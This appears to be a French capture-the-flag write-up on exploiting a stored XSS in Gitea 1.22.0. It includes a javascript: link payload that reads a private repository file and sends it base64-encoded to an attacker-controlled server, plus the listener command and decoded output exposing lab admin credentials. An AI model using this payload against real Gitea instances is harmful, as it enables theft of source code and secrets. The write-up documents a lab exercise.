---
icon: code
---

# XSS - vol du code source

### Vulnérabilité XSS sur Gitea (v1.22.0)

Sur `http://localhost:3000` ➜ **Gitea** accessible.

<figure><img src="../../.gitbook/assets/{1879616B-7399-4046-AD97-B5758EB0CB84}.png" alt=""><figcaption></figcaption></figure>

Connexion avec les identifiants d’Axel.

<figure><img src="../../.gitbook/assets/image (2942).png" alt=""><figcaption></figcaption></figure>

Vulnérabilité XSS connue.

<figure><img src="../../.gitbook/assets/image (2944).png" alt=""><figcaption></figcaption></figure>

On crée un projet avec une description contenant :

```bash
<a href=javascript:alert()>XSS test</a>
```

<figure><img src="../../.gitbook/assets/image (2947).png" alt=""><figcaption></figcaption></figure>

* Résultat:

<figure><img src="../../.gitbook/assets/image (2946).png" alt=""><figcaption></figcaption></figure>

### Mail intercepté via LinPEAS

<figure><img src="../../.gitbook/assets/image (2948).png" alt=""><figcaption></figcaption></figure>

Contenu d’un email :

* jobert@localhost doit vérifier le dépôt Gitea

<figure><img src="../../.gitbook/assets/image (2949).png" alt=""><figcaption></figcaption></figure>

On envoie un lien XSS contenant un script d’exfiltration qui lit le contenu de la page `index.php` du dépôt Gitea, l’encode en Base64, puis l’envoie vers notre serveur web

{% code overflow="wrap" %}
```bash
<a href="javascript:fetch('http://localhost:3000/administrator/Employee-management/raw/branch/main/index.php').then(response => response.text()).then(data => fetch('http://10.10.14.192:8080/?d=' + encodeURIComponent(btoa(unescape(encodeURIComponent(data))))));">PWNED</a>
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2952).png" alt=""><figcaption></figcaption></figure>

#### Via notre serveur web

```bash
python -m http.server 8080
```

<figure><img src="../../.gitbook/assets/image (2953).png" alt=""><figcaption></figcaption></figure>

#### Contenu exfiltré (base64 décodé) :

```bash
echo "PD9waHAKJHZhbGlkX3VzZXJuYW1lID0gJ2FkbWluJzsKJHZhbGlkX3Bhc3N3b3JkID0gJ0lLdzc1ZVIwTVI3Q01JeGhIMCc7CgppZiAoIWlzc2V0KCRfU0VSVkVSWydQSFBfQVVUSF9VU0VSJ10pIHx8ICFpc3NldCgkX1NFUlZFUlsnUEhQX0FVVEhfUFcnXSkgfHwgCiAgICAkX1NFUlZFUlsnUEhQX0FVVEhfVVNFUiddICE9ICR2YWxpZF91c2VybmFtZSB8fCAkX1NFUlZFUlsnUEhQX0FVVEhfUFcnXSAhPSAkdmFsaWRfcGFzc3dvcmQpIHsKICAgIAogICAgaGVhZGVyKCdXV1ctQXV0aGVudGljYXRlOiBCYXNpYyByZWFsbT0iRW1wbG95ZWUgTWFuYWdlbWVudCInKTsKICAgIGhlYWRlcignSFRUUC8xLjAgNDAxIFVuYXV0aG9yaXplZCcpOwogICAgZXhpdDsKfQoKaGVhZGVyKCdMb2NhdGlvbjogZGFzaGJvYXJkLnBocCcpOwpleGl0Owo%2FPgoK" | base64 -d 
```

* $valid\_username = 'admin';
* $valid\_password = 'IKw75eR0MR7CMIxhH0';

<figure><img src="../../.gitbook/assets/image (2954).png" alt=""><figcaption></figcaption></figure>
